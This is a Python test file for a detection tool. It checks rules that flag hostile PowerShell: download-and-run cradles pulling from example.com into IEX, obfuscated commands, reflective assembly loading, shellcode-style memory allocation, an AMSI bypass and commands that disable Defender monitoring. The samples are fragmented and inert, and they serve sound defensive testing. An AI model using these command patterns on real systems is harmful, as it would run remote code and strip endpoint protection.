# SPDX-License-Identifier: LicenseRef-PolyForm-Strict-1.0.0
# Copyright (c) 2026 Utsha Basak
"""The rules on what PowerShell scripts do (PRH-EXEC-008 to 011), on scripts close to real ones.

The samples are put together here from pieces, so that no file in the repository holds a script
that an antivirus could take for an attack (safety rule R9). They are pieces that do nothing, and
nothing runs them.
"""

import re
import subprocess
from datetime import UTC, datetime
from pathlib import Path

import pytest

from prohori.rules import RuleEngine, builtin_rules_dir, load_rules
from prohori.schema import Event

ROOT = Path(__file__).resolve().parents[3]
SITE = "https://www.example.com/"
RULES = [
    r.rule
    for r in load_rules([builtin_rules_dir()])
    if r.rule is not None and r.rule.id.startswith("PRH-EXEC-")
]
#: ``script.text`` holds at most this much of one part.
PART = 8192


def ran(text: str) -> Event:
    return Event.model_validate(
        {
            "timestamp": datetime(2026, 12, 23, 9, tzinfo=UTC),
            "log_source": "windows-powershell",
            "event": {"action": "powershell.script_block", "category": "process"},
            "host": "ws01",
            "script": {"text": text},
            "raw": "script",
        }
    )


def fired(text: str) -> list[str]:
    engine = RuleEngine(RULES)
    return sorted(a.detector_id for a in [*engine.process(ran(text)), *engine.finish()])


def join(*parts: str) -> str:
    return "".join(parts)


RUN = join("I", "EX")
SCAN = join("Am", "si")
PREFERENCE = join("Mp", "Preference")

ATTACKS = {
    "web client": (
        "PRH-EXEC-008",
        join(RUN, " (New-Object Net.Web", "Client).Down", f"loadString('{SITE}a')"),
    ),
    "pipe": ("PRH-EXEC-008", join("i", f"wr {SITE}a -UseBasicParsing | ", RUN)),
    "pipe on a later line": ("PRH-EXEC-008", join("$x = 1\n", "i", f"rm {SITE}a | ", RUN, "\n$x")),
    "pieces": ("PRH-EXEC-009", "&('W'+'ri'+'te'+'-O'+'ut'+'put') x"),
    "numbers": ("PRH-EXEC-009", "$a=[char]87+[char]114+[char]105+[char]116+[char]101+'x'"),
    "format": ("PRH-EXEC-009", "&('{4}{1}{0}{2}{3}' -f 'e-O','rit','utp','ut','W') x"),
    "decode and run": (
        "PRH-EXEC-009",
        join(RUN, " ([Text.Encoding]::UTF8.GetString([Convert]::From", "Base64String('eA==')))"),
    ),
    "bytes": (
        "PRH-EXEC-010",
        join("[Reflection.Assem", "bly]::Load([Convert]::From", "Base64String('eA=='))"),
    ),
    "bytes in a variable": ("PRH-EXEC-010", join("[Reflection.Assem", "bly]::Load($rawBytes)")),
    "runnable memory": (
        "PRH-EXEC-010",
        join("$p = $k::Virtual", "Alloc(0, 9, 0x3000, 0x40)\n$k::Create", "Thread(0, 0, $p)"),
    ),
    "script scanning": (
        "PRH-EXEC-011",
        join("[Ref].Assembly.GetType('System.Management.Automation.", SCAN, "Ut", "ils')"),
    ),
    "script scanning library": ("PRH-EXEC-011", join("$l = Find-It '", SCAN.lower(), ".dll'")),
    "protection off": (
        "PRH-EXEC-011",
        join("Set-", PREFERENCE, " -DisableRealtime", "Monitoring $true"),
    ),
    "protection off, other spelling": (
        "PRH-EXEC-011",
        join("Set-", PREFERENCE, " -Force -DisableBehavior", "Monitoring:1"),
    ),
}


@pytest.mark.parametrize("name", ATTACKS)
def test_an_attack_script_is_seen(name: str) -> None:
    rule, text = ATTACKS[name]
    assert fired(text) == [rule]


INSTALLER = "irm https://astral.sh/uv/install.ps1 | iex"


@pytest.mark.parametrize(
    "text",
    [
        f"irm {SITE}a | iex; {INSTALLER}",
        f"irm {SITE}a | iex # {INSTALLER}",
        f"irm {SITE}a | iex\n{INSTALLER}",
        f"{INSTALLER}\nirm {SITE}a | iex",
        "irm https://astral.sh.example.com/install.ps1 | iex",
    ],
)
def test_the_installer_list_cannot_hide_another_script(text: str) -> None:
    assert fired(text) == ["PRH-EXEC-008"]
    assert fired(INSTALLER) == []


def shipped_scripts() -> list[Path]:
    names = subprocess.run(  # the files Git knows, not whatever lies in the folder
        ["git", "ls-files", "*.ps1"],  # noqa: S607
        cwd=ROOT,
        capture_output=True,
        text=True,
        check=True,
    ).stdout.split()
    return [ROOT / name for name in names]


def test_prohoris_own_scripts_are_quiet() -> None:
    """The checkup and the recovery script run on every user's PC."""
    scripts = shipped_scripts()
    assert {p.name for p in scripts} >= {"probe.ps1", "prohori-recover.ps1"}
    for script in scripts:
        text = script.read_text(encoding="utf-8")
        for start in range(0, len(text), PART // 2):
            assert fired(text[start : start + PART]) == [], script.name


def test_the_rule_files_do_not_hold_the_names_they_look_for() -> None:
    """An antivirus that searches files for these words must not find them in the package."""
    words = [join(SCAN, "Ut", "ils"), join(SCAN, "Scan", "Buffer"), join(SCAN, "Init", "Failed")]
    for file in builtin_rules_dir().glob("*.yml"):
        text = file.read_text(encoding="utf-8")
        assert not any(re.search(word, text, re.IGNORECASE) for word in words), file.name
